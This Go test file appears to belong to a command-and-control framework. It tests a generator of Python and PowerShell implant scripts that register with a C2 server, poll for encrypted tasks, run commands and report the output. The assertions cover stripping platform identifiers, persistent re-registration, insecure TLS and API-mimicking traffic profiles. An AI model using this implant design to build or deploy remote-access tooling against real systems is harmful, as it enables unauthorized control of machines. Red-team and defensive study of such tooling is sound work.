package native

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Autumn-27/artex/config"
)

func TestGeneratePythonPayloadCompiles(t *testing.T) {
	script, err := GeneratePayload("linux", "python", PayloadParams{
		BaseURL: "https://203.0.113.10:8443", PathToken: "pt", PayloadToken: "tok", Secret: "sec", PollSeconds: 5,
	})
	if err != nil {
		t.Fatal(err)
	}
	for _, banned := range []string{"pojun", "破军", "spa-api-recon"} {
		if strings.Contains(strings.ToLower(script), banned) {
			t.Fatalf("payload 不应包含平台标识 %q", banned)
		}
	}
	dir := t.TempDir()
	file := filepath.Join(dir, "implant.py")
	if err := os.WriteFile(file, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	py, err := exec.LookPath("python")
	if err != nil {
		py, err = exec.LookPath("python3")
	}
	if err != nil {
		t.Skip("python not available")
	}
	if out, err := exec.Command(py, "-m", "py_compile", file).CombinedOutput(); err != nil {
		t.Fatalf("python syntax: %v\n%s", err, out)
	}
}

func TestGeneratePowerShellPayloadParses(t *testing.T) {
	script, err := GeneratePayload("windows", "powershell", PayloadParams{
		BaseURL: "https://203.0.113.10:8443", PathToken: "pt", PayloadToken: "tok", Secret: "sec", PollSeconds: 5,
	})
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	file := filepath.Join(dir, "implant.ps1")
	if err := os.WriteFile(file, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	pwsh, err := exec.LookPath("pwsh")
	if err != nil {
		pwsh, err = exec.LookPath("powershell")
	}
	if err != nil {
		t.Skip("pwsh not available")
	}
	check := `$e=$null; [void][System.Management.Automation.Language.Parser]::ParseFile('` + strings.ReplaceAll(file, `'`, `''`) + `',[ref]$null,[ref]$e); if($e.Count){$e|%{$_.Message}; exit 1}`
	if out, err := exec.Command(pwsh, "-NoProfile", "-Command", check).CombinedOutput(); err != nil {
		t.Fatalf("powershell parse: %v\n%s", err, out)
	}
}

// 回归：poll 响应是 {data: <sealed>}（或自定义 ENV_FIELD），脚本必须解密后再取 tasks；
// PowerShell 变量名大小写不敏感，响应变量不能叫 $poll（会覆盖 $POLL 间隔）。
func TestPayloadsDecryptPollResponse(t *testing.T) {
	py, _ := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if !strings.Contains(py, `open_env(resp[ENV_FIELD])`) || !strings.Contains(py, `ENV_FIELD = "data"`) {
		t.Fatal("python implant does not open the poll envelope via ENV_FIELD")
	}
	ps, _ := GeneratePayload("windows", "powershell", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if !strings.Contains(ps, "OpenEnv $resp.$ENV_FIELD") || !strings.Contains(ps, "$ENV_FIELD = 'data'") || strings.Contains(ps, "$poll = Send") {
		t.Fatal("powershell implant must decrypt poll data via $ENV_FIELD without shadowing $POLL")
	}
}

// 回归：容器/非交互 shell 里 USER/USERNAME 常为空，username 必须回落到 getpass，
// 否则会话列表整列显示空用户名（本地靶场实测）。
func TestPythonPayloadUsernameFallsBackToGetpass(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "getpass.getuser") || !strings.Contains(py, `"username": whoami()`) {
		t.Fatal("python implant must fall back to getpass for username")
	}
}

// 回归：首次注册遇到网络抖动/监听器重启窗口时不能直接退出（本地容器实测：
// 服务重启后 host.docker.internal 短暂不可达，脚本 register 抛 URLError 即死）。
// 两种模板都必须带指数退避的注册重试，时间戳/签名每次重算。
func TestPayloadsRetryInitialRegister(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "def register_forever") || !strings.Contains(py, "SID = register_forever()") {
		t.Fatal("python implant must retry initial registration")
	}
	ps, err := GeneratePayload("windows", "powershell", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(ps, "function Register-Implant") || !strings.Contains(ps, "while (-not $script:SID)") {
		t.Fatal("powershell implant must retry initial registration")
	}
}

// 回归：服务端重启会丢掉内存会话密钥，旧 SID 之后一律 401；植入体必须重新注册，
// 否则会话在 UI 里掉线、脚本却还活着空转，任务永远下发不到。
func TestPayloadsReRegisterAfterSessionLost(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "def establish") || !strings.Contains(py, `getattr(e, "code", None) == 401`) {
		t.Fatal("python implant must re-register on 401")
	}
	ps, err := GeneratePayload("windows", "powershell", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(ps, "function Establish") || !strings.Contains(ps, "$code -eq 401") {
		t.Fatal("powershell implant must re-register on 401")
	}
}

func TestPayloadsTelemetryTruthfulTruncationAndExitCode(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{
		BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s", MaxOutputBytes: 4096,
	})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "MAX_OUT = 4096") ||
		!strings.Contains(py, "out, rc, trunc = run(t[\"command\"])") ||
		!strings.Contains(py, `"truncated": trunc`) ||
		strings.Contains(py, `"truncated": False}`) {
		t.Fatal("python implant must report truthful truncated flag and respect MAX_OUT")
	}

	ps, err := GeneratePayload("windows", "powershell", PayloadParams{
		BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s", MaxOutputBytes: 4096,
	})
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{
		"[int]$MAXOUT = 4096",
		"$rc = if ($null -eq $LASTEXITCODE) { 0 } else { [int]$LASTEXITCODE }",
		"$isTrunc = $raw.Length -gt $MAXOUT",
		"$st = if ($rc -ne 0) { 'error' } else { 'done' }",
		`$errMsg = if ($rc -ne 0) { "exit code $rc" } else { '' }`,
		"truncated=$isTrunc",
	} {
		if !strings.Contains(ps, want) {
			t.Fatalf("powershell implant missing %q", want)
		}
	}
	if strings.Contains(ps, "status='done'; output=$out; error=''; truncated=$false") {
		t.Fatal("powershell implant must not hardcode status='done' or truncated=$false")
	}
}

func TestPyQuoteEscapesNulAndInvalidUTF8(t *testing.T) {
	got := pyQuote("a\x001\n\"b\"\\\xff")
	if !strings.Contains(got, `\x001`) {
		t.Fatalf("expected NUL escaped as \\x00, got %s", got)
	}
	if !strings.Contains(got, `\n\"b\"\\`) {
		t.Fatalf("expected standard escapes preserved, got %s", got)
	}
	if strings.Contains(got, "\xff") {
		t.Fatalf("invalid UTF-8 byte should be replaced, got %s", got)
	}
}

func TestPayloadsMalleableAndConfigDefaults(t *testing.T) {
	prev := config.Snapshot().Config.C2
	t.Cleanup(func() {
		config.UpdateSnapshot(func(s *config.RuntimeSnapshot) {
			s.Config.C2 = prev
		})
	})
	config.UpdateSnapshot(func(s *config.RuntimeSnapshot) {
		s.Config.C2.DefaultPollSeconds = 17
		s.Config.C2.DefaultJitterPct = 25
		s.Config.C2.MaxOutputBytes = 65536
	})

	p := PayloadParams{
		BaseURL: "https://c2.example:8443", PathToken: "pt", PayloadToken: "tok", Secret: "sec",
		ProxyURL:      "http://127.0.0.1:8080",
		InsecureTLS:   true,
		RegisterURI:   "/api/v1/init",
		PollURI:       "/api/v1/sync",
		ResultURI:     "/api/v1/ack",
		Headers:       map[string]string{"X-Custom": "alpha"},
		SignHeader:    "X-Sig",
		SessionCookie: "JSESSIONID",
		EnvelopeField: "blob",
	}
	py, err := GeneratePayload("linux", "python", p)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{
		"POLL = 17",
		"JITTER = 25",
		"MAX_OUT = 65536",
		`PROXY = "http://127.0.0.1:8080"`,
		"INSECURE_TLS = True",
		`REG_PATH = "/api/v1/init"`,
		`POLL_PATH = "/api/v1/sync"`,
		`RES_PATH = "/api/v1/ack"`,
		`SIGN_HEADER = "X-Sig"`,
		`SESSION_COOKIE = "JSESSIONID"`,
		`ENV_FIELD = "blob"`,
		`X-Custom`,
	} {
		if !strings.Contains(py, want) {
			t.Fatalf("python payload missing %q", want)
		}
	}

	ps, err := GeneratePayload("windows", "powershell", p)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{
		"[int]$POLL = 17",
		"[int]$JITTER = 25",
		"[int]$MAXOUT = 65536",
		`$PROXY = 'http://127.0.0.1:8080'`,
		"$INSECURE_TLS = $true",
		`$REG_PATH = '/api/v1/init'`,
		`$POLL_PATH = '/api/v1/sync'`,
		`$RES_PATH = '/api/v1/ack'`,
		`$SIGN_HEADER = 'X-Sig'`,
		`$SESSION_COOKIE = 'JSESSIONID'`,
		`$ENV_FIELD = 'blob'`,
		`'X-Custom'='alpha'`,
	} {
		if !strings.Contains(ps, want) {
			t.Fatalf("powershell payload missing %q", want)
		}
	}
}
